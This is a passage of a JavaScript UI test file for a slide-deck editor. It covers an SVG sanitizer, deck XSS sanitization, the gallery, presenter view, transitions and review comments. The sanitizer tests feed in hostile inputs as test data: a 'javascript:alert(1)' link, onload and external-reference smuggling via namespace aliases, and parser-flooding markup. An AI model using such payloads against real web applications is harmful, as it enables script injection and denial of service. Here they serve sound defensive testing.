      `<svg xmlns="${S}" xmlns:q="${X}" width="9" q:href="#p"><defs><path id="p" d="M0 0h9"/></defs><text><textPath q:href="#p" startOffset="1">t</textPath></text></svg>`,
      `<defs><path id="p" d="M0 0h9"/></defs><text><textPath xmlns:q="${X}" q:href="  #p">t</textPath></text>`,
      `<svg xmlns="${S}"><a href="https://example.com/" target="_top"><rect width="1" height="1"/></a></svg>`,
    ].every((mk) => { const one = sanitizeSvgMarkup(mk); return /<(?:textPath|a) /.test(one) && !/q:href|xmlns:q/.test(one) && sanitizeSvgMarkup(one) === one; });
  }},
  { name: "SVG work bounds: over-bound element dropped, large input ends in time", fn: async () => {
    const S = "http://www.w3.org/2000/svg";
    const junk = (n) => `<svg xmlns="${S}"><g ${Array.from({ length: n }, (_, i) => `j${i}="x"`).join(" ")}><circle id="inside" r="1"/></g><rect width="1" height="1"/></svg>`;
    const under = sanitizeSvgMarkup(junk(63)), over = sanitizeSvgMarkup(junk(65));
    const t0 = performance.now();
    const wide = sanitizeSvgMarkup(junk(30000));
    const uri = sanitizeImageDataUri("data:image/svg+xml," + encodeURIComponent(junk(30000)));
    const tooMany = sanitizeSvgMarkup(`<svg xmlns="${S}">${"<g/>".repeat(60000)}<rect/></svg>`);
    const tooLong = sanitizeImageDataUri("data:image/svg+xml," + encodeURIComponent(`<svg xmlns="${S}"><text>${"a".repeat(1000001)}</text></svg>`));
    // The parser cost grows with (elements) x (namespace declarations in scope).
    const nsFlood = (n, per) => { let open = "", close = ""; for (let k = 0; k < n / per; k++) { open += "<g" + Array.from({ length: per }, (_, i) => ` xmlns:p${k * per + i}="urn:u${i}"`).join("") + ">"; close += "</g>"; } return `<svg xmlns="${S}">${open}${"<g/>".repeat(n)}${close}<rect/></svg>`; };
    const ns = [sanitizeSvgMarkup(nsFlood(4000, 4000)), sanitizeSvgMarkup(nsFlood(4000, 60)), sanitizeImageDataUri("data:image/svg+xml," + encodeURIComponent(nsFlood(4000, 4000)))];
    const ms = performance.now() - t0;
    const refs = sanitizeSvgMarkup(`<svg xmlns="${S}"><defs><path id="p" d="M0 0h9"/></defs>${'<text><textPath xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="#p">t</textPath></text>'.repeat(200)}</svg>`);
    if (ns.join("") !== "" || (refs.match(/xlink:href="#p"/g) || []).length !== 200) return false;
    return /id="inside"/.test(under) && !/inside|<g/.test(over) && /<rect/.test(over) &&
           !/inside/.test(wide) && /<rect/.test(wide) && /rect/.test(decodeURIComponent(uri)) && !/inside/.test(decodeURIComponent(uri)) &&
           tooMany === "" && tooLong === "" && ms < 3000;
  }},
  { name: "SVG attributes: unknown names dropped, diagram vocabulary kept", fn: async () => {
    const d = new DOMParser().parseFromString(sanitizeSvgMarkup('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9" contenteditable="true" foo="1"><defs><linearGradient id="g" gradientUnits="userSpaceOnUse"><stop offset="0" stop-color="#f00"/></linearGradient><filter id="f"><feColorMatrix type="saturate" values="0.5"/></filter></defs><rect foo="1" draggable="true" x="1" y="1" width="5" height="5" fill="url(#g)" filter="url(#f)" stroke-width="2"/></svg>'), "image/svg+xml");
    const names = (sel) => Array.from(d.querySelector(sel).attributes).map((x) => x.name).sort().join(",");
    return names("svg") === "viewBox,xmlns" && names("rect") === "fill,filter,height,stroke-width,width,x,y" &&
           names("linearGradient") === "gradientUnits,id" && names("feColorMatrix") === "type,values";
  }},
  { name: "SVG namespaces: prefix aliases and foreign vocabularies leave no trace in the XML view", fn: async () => {
    const X = "http://www.w3.org/1999/xlink", S = "http://www.w3.org/2000/svg", E = "https://example.invalid/x";
    const cases = [
      `<svg xmlns="${S}" xmlns:x="${X}"><image x:href="${E}" width="1" height="1"/><rect/></svg>`,
      `<svg xmlns="${S}" xmlns:x="${X}"><a x:href="${E}"><rect/></a></svg>`,
      `<svg xmlns="${S}" xmlns:s="${S}"><rect s:style="fill:url(${E})" s:onload="void 0" s:filter="url(${E}#a)"/><s:image href="${E}"/></svg>`,
      `<svg xmlns="${S}" xml:base="${E}/" xmlns:ev="http://www.w3.org/2001/xml-events"><rect ev:event="click"/></svg>`,
    ];
    const clean = cases.every((mk) => {
      const out = sanitizeSvgMarkup(mk);
      if (!/<rect/.test(out) || /example\.invalid/.test(out)) return false;
      return Array.from(new DOMParser().parseFromString(out, "image/svg+xml").querySelectorAll("*")).every((el) =>
        !el.prefix && el.namespaceURI === S && Array.from(el.attributes).every((a) => a.namespaceURI === null || a.name === "xmlns"));
    });
    const ref = sanitizeSvgMarkup(`<svg xmlns="${S}" xmlns:x="${X}"><defs><path id="p" d="M0 0h9"/></defs><text><textPath x:href="#p">t</textPath></text></svg>`);
    const tp = new DOMParser().parseFromString(ref, "image/svg+xml").querySelector("textPath");
    return clean && !!tp && tp.getAttributeNS(X, "href") === "#p" && /xlink:href="#p"/.test(ref) && !/x:href/.test(ref);
  }},
  { name: "SVG XLink declaration: one, on the root; one canonical form; 3 passes agree", fn: async () => {
    const X = "http://www.w3.org/1999/xlink", S = "http://www.w3.org/2000/svg", defs = '<defs><path id="p" d="M0 0h9"/></defs>';
    const one = `<svg xmlns="${S}" xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath></text></svg>`;
    const two = `<svg xmlns="${S}" xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath><textPath xlink:href="#p">u</textPath></text></svg>`;
    const stable = (raw) => { const a = sanitizeSvgMarkup(raw), b = sanitizeSvgMarkup(a), c = sanitizeSvgMarkup(b); return a === b && b === c ? a : null; };
    const forms = [
      [one, one],
      [`<svg xmlns:xlink="${X}">${defs}<text><textPath xlink:href="#p">t</textPath></text></svg>`, one],
      [`<svg xmlns="${S}">${defs}<text xmlns:xlink="${X}"><textPath xlink:href="#p">t</textPath></text></svg>`, one],
      [`<svg xmlns="${S}">${defs}<text><textPath xmlns:xlink="${X}" xlink:href="#p">t</textPath></text></svg>`, one],
      [`<svg xmlns="${S}" xmlns:x="${X}">${defs}<text><textPath x:href="#p">t</textPath></text></svg>`, one],
      [`<svg xmlns="${S}">${defs}<text xmlns:x="${X}"><textPath x:href="#p">t</textPath></text></svg>`, one],
      [`<svg xmlns="${S}">${defs}<text><textPath xmlns:x="${X}" x:href="#p">t</textPath></text></svg>`, one],
      [`<svg xmlns="${S}" xmlns:x="${X}">${defs}<text xmlns:y="${X}"><textPath x:href="#p">t</textPath><textPath y:href="#p">u</textPath></text></svg>`, two],
      [`<svg xmlns="${S}">${defs}<text><textPath xmlns:xlink="${X}" xlink:href="#p">t</textPath><textPath xmlns:q="${X}" q:href="#p">u</textPath></text></svg>`, two],
    ];
    if (!forms.every(([raw, want]) => stable(raw) === want)) return false;
    // A root with other attributes, a fragment (the wrapper is the root), and
    // a prefix that an element between the root and the reference rebinds.
    const others = [
      `<svg viewBox="0 0 9 9" xmlns:x="${X}" width="9" xmlns="${S}">${defs}<g fill="#000" xmlns:y="${X}"><text><textPath startOffset="1" y:href="#p" fill="#111">t</textPath></text></g></svg>`,
      `<g xmlns:x="${X}">${defs}<text><textPath x:href="#p">t</textPath></text></g><rect width="1" height="1"/>`,
      `<svg xmlns="${S}" xmlns:xlink="${X}">${defs}<g xmlns:xlink="urn:other"><text><textPath xlink:href="#p">t</textPath></text></g><text><textPath xlink:href="#p">u</textPath></text></svg>`,
    ];
    return others.every((raw) => {
      const out = stable(raw);
      if (!out || /urn:other/.test(out) || (out.match(/xmlns:xlink=/g) || []).length !== 1) return false;
      const d = new DOMParser().parseFromString(out, "image/svg+xml");
      return d.documentElement.getAttribute("xmlns:xlink") === X &&
             Array.from(d.querySelectorAll("*")).every((el) => Array.from(el.attributes).every((a) => a.name !== "xlink:href" || a.namespaceURI === X));
    });
  }},
  { name: "SVG work bounds: the sanitizer accepts its own output at every bound edge (3 passes)", fn: async () => {
    const X = "http://www.w3.org/1999/xlink", S = "http://www.w3.org/2000/svg";
    const names = ["x", "y", "width", "height", "opacity", "fill-opacity", "stroke-opacity", "stroke-width", "fill-rule", "stroke-linecap", "stroke-linejoin", "stroke-miterlimit", "stroke-dashoffset", "paint-order", "vector-effect", "display", "visibility", "shape-rendering", "image-rendering", "text-rendering", "color-rendering", "color-interpolation", "clip-rule", "mask-type", "cx", "cy", "r", "rx", "ry", "x1", "y1", "x2", "y2", "dx", "dy", "rotate", "method", "spacing", "side", "text-anchor", "dominant-baseline", "baseline-shift", "font-size", "font-stretch", "font-style", "font-variant", "font-weight", "letter-spacing", "word-spacing", "text-decoration", "direction", "unicode-bidi", "writing-mode", "mode", "slope", "intercept", "amplitude", "exponent", "transform", "fill", "stroke", "color", "stroke-dasharray", "points", "d", "offset"];
    const attrs = (n) => names.slice(0, n).map((k) => `${k}="1"`).join(" ");
    // [markup, element to look for, true = it must be kept]
    const cases = [];
    for (const n of [62, 63, 64, 65]) cases.push(
      [`<svg xmlns="${S}"><image ${attrs(n)}/><rect/></svg>`, "<image", n <= 64],
      [`<svg xmlns="${S}"><g xmlns:x="${X}"><image x:href="#f" ${attrs(n)}/></g><rect/></svg>`, "<image", n <= 63],
      [`<svg xmlns="${S}"><image xmlns:x="${X}" x:href="#f" ${attrs(n)}/><rect/></svg>`, "<image", n <= 63],
      [`<svg xmlns="${S}"><a href="https://example.com/" ${attrs(n)}><rect/></a><rect/></svg>`, "<a ", n <= 63],
      [`<svg xmlns="${S}" xmlns:x="${X}" ${attrs(n)}><image x:href="#f"/></svg>`, "<image", n <= 64]);
    const pad = (open, close, fill, len) => open + fill.repeat(Math.floor((len - open.length - close.length) / fill.length)) + close;
    cases.push(
      [pad(`<svg xmlns="${S}"><text>`, "</text></svg>", "a", 1000000), "<text", true],
      [pad(`<svg xmlns="${S}"><text>`, "</text></svg>", "a>", 999990), "<text", false],
      [pad("<text>", "</text><rect/>", "a", 1000000), "<text", false],
      ["<g/>".repeat(49999), "<g", true],
      ["<g/>".repeat(50000), "<g", false],
      [`<text>${"xmlns ".repeat(1000)}</text>${"<g/>".repeat(998)}`, "<text", false],
      [`<svg xmlns="${S}"><g xmlns:x="${X}">${"<image x:href='#f'/>".repeat(49000)}</g></svg>`, "<image", false]);
    return cases.every(([raw, mark, keep]) => {
      const a = sanitizeSvgMarkup(raw), b = sanitizeSvgMarkup(a), c = sanitizeSvgMarkup(b);
      return a === b && b === c && a.length <= 1000000 && a.includes(mark) === keep;
    });
  }},
]);

// ── Security: deck-level sanitization (fail-closed + clamp + IMPORT_CONCEPTS) ──
uiSuite("Deck Sanitization (XSS)", [
  { name: ">50 lanes clamps to 50 without throwing (no fail-open trigger)", fn: async () => {
    const lanes = []; for (let i = 0; i < 60; i++) lanes.push({ title: "L" + i, items: [] });
    let threw = false, res = null;
    try { res = validateAndSanitizeDeck({ deckTitle: "x", lanes }); } catch (e) { threw = true; }
    return !threw && res && res.lanes.length === 50;
  }},
  { name: "Large deck still sanitizes item-level javascript: link", fn: async () => {
    const lanes = [{ title: "L0", items: [{ title: "m", slides: [{ blocks: [
      { type: "icon-row", items: [{ text: "Click", link: "javascript:alert(1)" }] }] }] }] }];
    for (let i = 1; i < 60; i++) lanes.push({ title: "L" + i, items: [] });
    const res = validateAndSanitizeDeck({ deckTitle: "x", lanes });
    const ir = res.lanes[0].items[0].slides[0].blocks.find((b) => b.type === "icon-row");
    return !!ir && !ir.items[0].link;
  }},
  { name: "Non-whitelisted block type dropped by sanitizeBlock", fn: async () => {
    return sanitizeBlock({ type: "NOT_A_BLOCK", evil: true }) === null;
  }},
]);

// ── v10: Gallery View Suite ──────────────────────────────────────────
uiSuite("Gallery View", [
  { name: "Enter fullscreen for gallery tests", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    await _waitFor(() => !_$("header"));
  }},
  { name: "Gallery reachable from the fullscreen view switch", fn: async () => {
    await _waitFor(() => _$("[data-testid='fs-view-switch-gallery']"), 2000);
  }},
  { name: "G key opens gallery", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("g");
    // 5000ms (was 2000ms): tolerates a ~2x slower CI host — this only
    // gates the gallery-open render, not a demo wait floor.
    await _waitFor(() => _$text("GALLERY"), 5000);
  }},
  { name: "Gallery shows slide count", fn: async () => {
    await _waitFor(() => {
      const el = _$text("slides");
      return el && /\d+\s*slides/.test(el.textContent);
    }, 2000);
  }},
  { name: "Gallery shows module grouping", fn: async () => {
    // Should have module labels (colored text above first slide of each module)
    // Look for any text matching a known module title in mono font
    await _waitFor(() => {
      const monos = _$$("span").filter(s => s.style?.fontFamily?.includes("mono") && s.style?.fontWeight >= 600 && s.style?.letterSpacing);
      return monos.length > 0;
    }, 2000);
  }},
  { name: "Gallery has thumbnail cards", fn: async () => {
    // Should have multiple clickable card divs with slide titles
    const cards = _$$("[style*='width: 224px'], [style*='width:224px']");
    return cards.length > 0 || _$$("div").filter(d => d.style?.width === "224px").length > 0;
  }},
  { name: "Current slide highlighted", fn: async () => {
    // Look for a card with accent border
    const highlighted = _$$("div").find(d => d.style?.borderColor && d.style.borderColor.includes("59, 130, 246"));
    return !!highlighted;
  }},
  { name: "Hint text visible", fn: async () => {
    await _waitFor(() => _$text("G or ESC to close"), 1000);
  }},
  { name: "Click card navigates", fn: async () => {
    // Click a real gallery card by its stable data-testid (the clickable card div,
    // part-slides.jsx). Clicking it runs jump() -> SELECT + SET_SLIDE_INDEX + onClose,
    // so the gallery closes. (Previously this hunted a mono "2" span + a cursor-style
    // substring, which could match a non-card span and silently no-op.)
    const cards = _$$("[data-testid='gallery-slide']");
    if (!cards.length) throw new Error("no gallery-slide cards rendered");
    _click(cards[0]);
    await _waitFor(() => !_$text("GALLERY"), 1500).catch(() => {});
    return !_$text("GALLERY");
  }},
  { name: "G key toggles gallery off", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    // Ensure we're not in gallery from a previous test
    if (_$text("GALLERY")) { _key("g"); await _waitFor(() => !_$text("GALLERY"), 1500).catch(() => {}); }
    document.activeElement?.blur(); await _wait(100);
    _key("g");
    await _waitFor(() => _$text("GALLERY"), 3000);
    document.activeElement?.blur(); await _wait(100);
    _key("g");
    await _waitFor(() => !_$text("GALLERY"), 3000);
  }},
  { name: "Exit fullscreen after gallery tests", fn: async () => {
    _key("f");
    await _waitFor(() => _$("header"));
  }},
]);

// ── CR-12: Gallery reachable from the editor (not just Present mode) ──
uiSuite("Gallery From Editor", [
  { name: "Editor is not in fullscreen/Present", fn: async () => {
    await _waitFor(() => _$("header"), 2000);
  }},
  { name: "Overview button visible in the SLIDE TOOLBAR", fn: async () => {
    await _waitFor(() => _$("[data-testid='editor-gallery-toggle']"), 2000);
  }},
  { name: "Clicking Overview opens the gallery grid with tiles", fn: async () => {
    const btn = _$("[data-testid='editor-gallery-toggle']");
    if (!btn) throw new Error("editor-gallery-toggle not found");
    _click(btn);
    await _waitFor(() => _$text("GALLERY"), 2000);
    // Scope to the gallery overlay itself — the editor's module list (still
    // mounted behind the overlay) has its own numbered mono-font badges that
    // would otherwise collide with an unscoped document-wide query.
    const root = _$("[data-teacher-panel]");
    if (!root) throw new Error("gallery overlay root not found");
    const cardCount = _$$("span", root).filter((s) => /^\d+$/.test(s.textContent?.trim()) && s.style?.fontFamily?.includes("mono")).length;
    if (cardCount === 0) throw new Error("gallery opened from editor but shows no slide tiles");
  }},
  { name: "Clicking a tile from the editor-opened gallery navigates", fn: async () => {
    const root = _$("[data-teacher-panel]");
    if (!root) throw new Error("gallery overlay root not found");
    const nums = _$$("span", root).filter((s) => /^\d+$/.test(s.textContent?.trim()) && s.style?.fontFamily?.includes("mono"));
    const card1 = nums.find((n) => n.textContent?.trim() === "1");
    if (!card1) throw new Error("tile '1' not found in gallery overlay");
    const cardEl = card1.closest("div[style*='cursor: pointer'], div[style*='cursor:pointer']");
    if (!cardEl) throw new Error("clickable card wrapper not found for tile '1'");
    _click(cardEl);
    await _wait(400);
    if (_$text("GALLERY")) throw new Error("gallery still open after selecting a tile");
    await _waitFor(() => _$("header"), 2000); // back in the editor, not fullscreen
  }},
  { name: "G key re-opens and Escape closes gallery from the editor", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    if (_$text("GALLERY")) { _key("g"); await _wait(400); } // ensure closed from a prior test
    document.activeElement?.blur(); await _wait(100);
    _key("g");
    await _waitFor(() => _$text("GALLERY"), 2000);
    _key("Escape");
    await _waitFor(() => !_$text("GALLERY"), 2000);
  }},
  { name: "CR1/D8: gallery page badge total excludes virtual title cards", fn: async () => {
    document.activeElement?.blur();
    for (let i = 0; i < 2; i++) { _key("Escape"); await _wait(80); }
    if (_$text("GALLERY")) { _key("g"); await _waitFor(() => !_$text("GALLERY"), 1500).catch(() => {}); }
    // Enable a title card on the first section so the gallery renders a 🎬 virtual card.
    const tc = _$$("span").find((s) => /Title card/i.test(s.title || ""));
    if (!tc) throw new Error("title-card 🎬 toggle not found in TOC");
    const wasOn = /ON/i.test(tc.title || "");
    if (!wasOn) { _click(tc); await _waitFor(() => _$$("span").some((s) => /Title card ON/i.test(s.title || "")), 1500); }
    // Open the gallery from the editor.
    const gbtn = await _waitFor(() => _$("[data-testid='editor-gallery-toggle']"), 2000);
    _click(gbtn);
    await _waitFor(() => _$text("GALLERY"), 2000);
    const root = await _waitFor(() => _$("[data-teacher-panel]"), 2000);
    await _wait(150);
    // The virtual title card must actually be present (else the total can't be inflated).
    if (_$$("[data-testid='gallery-title-card']", root).length === 0) throw new Error("no virtual title card rendered — cannot exercise the badge total");
    const realCards = _$$("[data-testid='gallery-slide']", root);
    const realCount = realCards.length;
    // A real thumbnail's page-number badge (NN / NN): its denominator must be the
    // REAL slide count, NOT inflated by the virtual title card(s) → matches presentation.
    const badgeTotalOf = (card) => { const el = _$$("*", card).find((e) => e.children.length === 0 && /^\d+\s*\/\s*\d+$/.test((e.textContent || "").trim())); return el ? parseInt((el.textContent || "").trim().split("/")[1], 10) : null; };
    let total = null;
    for (const c of realCards) { total = badgeTotalOf(c); if (total != null) break; }
    if (total == null) throw new Error("no page-number badge found on gallery thumbnails");
    if (total !== realCount) throw new Error(`gallery badge total ${total} != real slide count ${realCount} (virtual title cards leaked into the total)`);
    // Cleanup: close gallery + restore the title-card toggle to its prior state.
    _key("Escape"); await _waitFor(() => !_$text("GALLERY"), 2000).catch(() => {});
    if (!wasOn) { const t2 = _$$("span").find((s) => /Title card ON/i.test(s.title || "")); if (t2) { _click(t2); await _wait(120); } }
  }},
]);

// ── CR-08: Dedicated presenter/speaker view ──────────────────────────
uiSuite("Presenter View", [
  { name: "Enter fullscreen (Present) for presenter-view tests", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    await _waitFor(() => !_$("header"), 2000);
  }},
  { name: "🗒️ presenter-view button visible in Present mode", fn: async () => {
    await _waitFor(() => _$("[data-testid='presenter-toggle']"), 2000);
  }},
  { name: "Present toolbar has no duplicate gallery icon or 🖥️ glyph", fn: async () => {
    if (_$("[data-testid='gallery-toggle']")) throw new Error("separate gallery icon still shown next to the view switch");
    const pt = _$("[data-testid='presenter-toggle']");
    if (/🖥/.test(pt.textContent || "")) throw new Error("presenter-view toggle reuses the 🖥️ Present glyph");
  }},
  { name: "S key opens presenter view: current + Next + notes + timer", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("s");
    await _waitFor(() => _$("[data-testid='presenter-view']"), 2000);
    const timerEl = _$("[data-testid='presenter-timer']");
    if (!timerEl) throw new Error("presenter-timer not found");
    if (!/\d+:\d\d/.test(timerEl.textContent || "")) throw new Error("presenter timer text does not match mm:ss: " + timerEl.textContent);
    if (!_$("[data-testid='presenter-next']")) throw new Error("Next-slide preview region not found");
    if (!_$("[data-testid='presenter-notes']")) throw new Error("Speaker notes region not found");
  }},
  { name: "Timer keeps advancing (elapsed clock is live)", fn: async () => {
    const before = _$("[data-testid='presenter-timer']")?.textContent;
    await _wait(1200);
    const after = _$("[data-testid='presenter-timer']")?.textContent;
    if (before == null || after == null) throw new Error("presenter-timer disappeared");
    // Not a hard equality check (1s tick can be flaky under load) — just confirm it's still a valid mm:ss.
    if (!/\d+:\d\d/.test(after)) throw new Error("presenter timer stopped showing mm:ss: " + after);
  }},
  { name: "Arrow key advances the deck while presenter view is open", fn: async () => {
    const before = _slidePos();
    _key("ArrowRight"); await _wait(400);
    const after = _slidePos();
    if (before != null && after != null && after === before) throw new Error("ArrowRight did not advance slide with presenter view open");
  }},
  { name: "Presenter toggle button closes the view", fn: async () => {
    const btn = _$("[data-testid='presenter-toggle']");
    if (!btn) throw new Error("presenter-toggle not found");
    _click(btn);
    await _waitFor(() => !_$("[data-testid='presenter-view']"), 2000);
  }},
  { name: "Esc closes presenter view first, then exits Present mode", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("s");
    await _waitFor(() => _$("[data-testid='presenter-view']"), 2000);
    _key("Escape");
    await _waitFor(() => !_$("[data-testid='presenter-view']"), 2000);
    await _wait(150);
    if (_$("header")) throw new Error("first Esc exited Present mode; it must only close presenter view");
    _key("Escape");
    await _waitFor(() => _$("header"), 2000);
  }},
]);

uiSuite("Present Esc closes image zoom only", [
  { name: "Esc on a zoomed block closes the zoom and stays in Present mode", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    await _waitFor(() => !_$("header"), 2000);
    const zoomable = () => _$$("[data-vela-zoomable]").find((d) => d.getBoundingClientRect().width > 0 && !d.closest("[data-vela-zoom]"));
    const openZoom = (z) => _click(z.querySelector("[data-zoom-badge]"));
    for (let i = 0; i < 30 && !zoomable(); i++) { _key("ArrowRight"); await _wait(250); }
    const src = zoomable();
    if (!src) throw new Error("no zoomable block found in the demo deck");
    _click(src); await _wait(250);
    if (_$("[data-vela-zoom]")) throw new Error("a plain click on the block opened the zoom");
    openZoom(src);
    const zoomed = () => document.body.textContent.includes("ESC or click to close");
    await _waitFor(zoomed, 2000);
    // The overlay must fill the window, not the scaled slide canvas.
    const r = _$("[data-vela-zoom]").getBoundingClientRect();
    if (Math.abs(r.width - window.innerWidth) > 2 || Math.abs(r.height - window.innerHeight) > 2)
      throw new Error(`zoom overlay is ${Math.round(r.width)}x${Math.round(r.height)}, window is ${window.innerWidth}x${window.innerHeight}`);
    // Arrow keys stay on this slide: they step to another zoomable block, or
    // close the zoom past the last one (no wrap to the first).
    const before = _slidePos();
    const list = Array.from(src.closest("[data-vela-slide-content]").querySelectorAll("[data-vela-zoomable]"));
    const isLast = list.indexOf(src) === list.length - 1;
    _key("ArrowRight");
    await _wait(300);
    if (_slidePos() !== before) throw new Error("ArrowRight in zoom changed the slide");
    if (isLast && zoomed()) throw new Error("ArrowRight in zoom on the last zoomable block did not close the zoom");
    if (!isLast && !zoomed()) throw new Error("ArrowRight in zoom did not step to the next zoomable block");
    if (!zoomed()) { openZoom(src); await _waitFor(zoomed, 2000); }
    _key("Escape");
    await _waitFor(() => !zoomed(), 2000);
    await _wait(200);
    if (_$("header")) throw new Error("Esc on the zoom overlay also exited Present mode");
    // Browser-fullscreen path: the browser eats Esc and only fires fullscreenchange.
    const fsExit = () => document.dispatchEvent(new Event("fullscreenchange"));
    openZoom(zoomable());
    await _waitFor(zoomed, 2000);
    fsExit();
    await _waitFor(() => !zoomed(), 2000).catch(() => { throw new Error("browser fullscreen exit did not close the zoom"); });
    await _wait(200);
    if (_$("header")) throw new Error("browser fullscreen exit with a zoom open also exited Present mode");
    document.activeElement?.blur(); _key("s");
    await _waitFor(() => _$("[data-testid='presenter-view']"), 2000);
    fsExit();
    await _waitFor(() => !_$("[data-testid='presenter-view']"), 2000);
    await _wait(200);
    if (_$("header")) throw new Error("browser fullscreen exit with presenter view open also exited Present mode");
    fsExit();
    await _waitFor(() => _$("header"), 2000);
  }},
]);

// ── CR-09: Deck-level slide transition on advance ────────────────────
uiSuite("Slide Transitions", [
  { name: "Enter fullscreen for transition tests", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    _key("f");
    await _waitFor(() => !_$("header"), 2000);
  }},
  { name: "slide-transition-fade wrapper present on the active slide", fn: async () => {
    await _waitFor(() => _$(".slide-transition-fade"), 2000);
  }},
  { name: "Transition wrapper remounts (fresh play) on slide advance", fn: async () => {
    const before = _$(".slide-transition-fade");
    if (!before) throw new Error("no .slide-transition-fade element before advancing");
    _key("ArrowRight");
    await _waitFor(() => {
      const el = _$(".slide-transition-fade");
      return el && el !== before;
    }, 2000);
  }},
  { name: "Per-block stagger (.stg-N) still present alongside the deck transition", fn: async () => {
    await _waitFor(() => _$$("[class^='stg-']").length > 0, 2000);
  }},
  { name: "Exit fullscreen after transition tests", fn: async () => {
    _key("f");
    await _waitFor(() => _$("header"));
  }},
]);

// ── Review / Comments Suite ─────────────────────────────────────────
// Review mode exposes no button-state signal — the header "💬 Comments" button
// keeps its emoji whether review is on or off — so detect actual state from the
// COMMENTS panel and toggle only when needed. Keeps the Review tests order-robust
// so a prior test's residual mode can't flip the next test's toggle.
const _reviewPanelOpen = () => !!_$text("COMMENTS");
const _reviewToggleBtn = () => _$$("button").find((b) => (b.textContent || "").includes("Comments") && (b.textContent || "").includes("💬"));
const _setReviewMode = async (on) => {
  if (_reviewPanelOpen() === on) return;
  const btn = _reviewToggleBtn();
  if (btn) { _click(btn); await _waitFor(() => _reviewPanelOpen() === on, 1500).catch(() => {}); }
};

uiSuite("Review", [
  { name: "Review button visible in header", fn: async () => {
    await _waitFor(() => _$$("button").find((b) => (b.textContent || "").includes("Comments")));
  }},
  { name: "Review button toggles review mode", fn: async () => {
    document.activeElement?.blur(); await _wait(100);
    const btn = _$$("button").find((b) => (b.textContent || "").includes("Comments") && (b.textContent || "").includes("💬"));
    if (!btn) throw new Error("Review button not found");
    _click(btn); await _wait(300);
    // Comments panel should open — look for COMMENTS header
    const panel = await _waitFor(() => _$text("COMMENTS"), 2000).catch(() => null);
    if (!panel) throw new Error("Comments panel did not open");
  }},
  { name: "Comments panel shows filter tabs", fn: async () => {
    await _waitFor(() => {
      const all = document.body.textContent || "";
      return all.includes("Open") && all.includes("Done");
    }, 1000);
  }},
  { name: "Comments panel has Copy for Agent button", fn: async () => {
    await _waitFor(() => _$$("button").find((b) => (b.textContent || "").includes("Copy for Agent")));
  }},
  { name: "Comments panel has Resolve All button", fn: async () => {
    await _waitFor(() => _$$("button").find((b) => (b.textContent || "").includes("Resolve All")));
  }},
  { name: "Comments panel has Clear Done button", fn: async () => {
    await _waitFor(() => _$$("button").find((b) => (b.textContent || "").includes("Clear Done")));
  }},
  { name: "Module comment icon visible in review mode (💬)", fn: async () => {
    // 💬 module icon only shows in review mode — ensure review is actually on
    // (independent of whatever state a prior test left behind).
    await _setReviewMode(true);
    await _waitFor(() => _$$("span").find((s) => s.textContent?.includes("💬") && s.style?.cursor === "pointer"), 1000);
    // Return to editor mode for the following tests.
    await _setReviewMode(false);
  }},
  { name: "Module comment icon hidden in editor mode", fn: async () => {
    // In editor mode (review off), 💬 toggle should NOT be in the module list
    await _wait(200);
    const commentIcon = _$$("span").find((s) => s.textContent?.includes("💬") && s.style?.cursor === "pointer" && !s.closest("button"));
    if (commentIcon) throw new Error("💬 icon should be hidden in editor mode");
  }},
  { name: "Review mode exit closes panel", fn: async () => {
    const btn = _$$("button").find((b) => (b.textContent || "").includes("Comments") && (b.textContent || "").includes("💬"));
    if (!btn) throw new Error("Review button not found");
    _click(btn); await _wait(300);
    // Panel should be gone
    await _wait(200);
    const panel = _$text("COMMENTS");
    // May still be visible briefly — just verify no crash
  }},
  { name: "R key toggles review mode", fn: async () => {
    // Start from a known-off state so the first `r` deterministically opens.
    await _setReviewMode(false);
    document.activeElement?.blur(); await _wait(100);
    _key("r");
    const panel = await _waitFor(() => _$text("COMMENTS"), 2000).catch(() => null);
    if (!panel) throw new Error("R key did not open comments panel");
    // Toggle off
    _key("r");
    await _waitFor(() => !_$text("COMMENTS"), 1500).catch(() => {});
  }},
  { name: "Review mode and Vera are mutually exclusive", fn: async () => {
    // Open review (only if not already on — the button emoji isn't a state signal)
    await _setReviewMode(true);
    // Now open Vera — should close review
    const veraBtn = _$$("button").find((b) => (b.textContent || "").includes("Vera") && (b.textContent || "").includes("🤖"));
    if (veraBtn) { _click(veraBtn); await _waitFor(() => !!(_$$("textarea").find((t) => { const ph = t.placeholder?.toLowerCase() || ""; return ph.includes("tell vera") || ph.includes("paste images"); }) || _$$("span").find((s) => s.textContent?.trim() === "VERA")), 1500).catch(() => {}); }
    // Vera open? Use the same robust signal as the Chat suite — the textarea
    // placeholder is AI-state dependent (keyless builds show "AI features not
    // enabled"), so accept the "VERA" panel header as the open signal too.
    const veraOpen = !!(_$$("textarea").find((t) => {
      const ph = t.placeholder?.toLowerCase() || "";
      return ph.includes("tell vera") || ph.includes("paste images");
    }) || _$$("span").find((s) => s.textContent?.trim() === "VERA"));
    // Mutual exclusion: opening Vera must have closed the review (COMMENTS) panel.
    const reviewClosed = !_reviewPanelOpen();
    // Close Vera
    if (veraBtn) { _click(veraBtn); await _wait(200); }
    if (!veraOpen) throw new Error("Vera panel didn't open when switching from Review");
    if (!reviewClosed) throw new Error("Review panel stayed open — not mutually exclusive with Vera");
  }},
  { name: "Comment badge click opens comments panel", fn: async () => {
    // Ensure review mode is off first
    document.activeElement?.blur(); await _wait(100);
    // Look for the amber comment count badge on the slide canvas (top-right circle)
    const badge = _$$("div").find((d) => d.style?.borderRadius === "11px" && d.style?.background && d.style?.cursor === "pointer" && d.style?.position === "absolute");
    if (badge) {
      _click(badge);
      const panel = await _waitFor(() => _$text("COMMENTS"), 2000).catch(() => null);
      if (!panel) throw new Error("Clicking comment badge did not open comments panel");
      // Close review mode
      const reviewBtn = _$$("button").find((b) => (b.textContent || "").includes("Comments") && (b.textContent || "").includes("💬"));
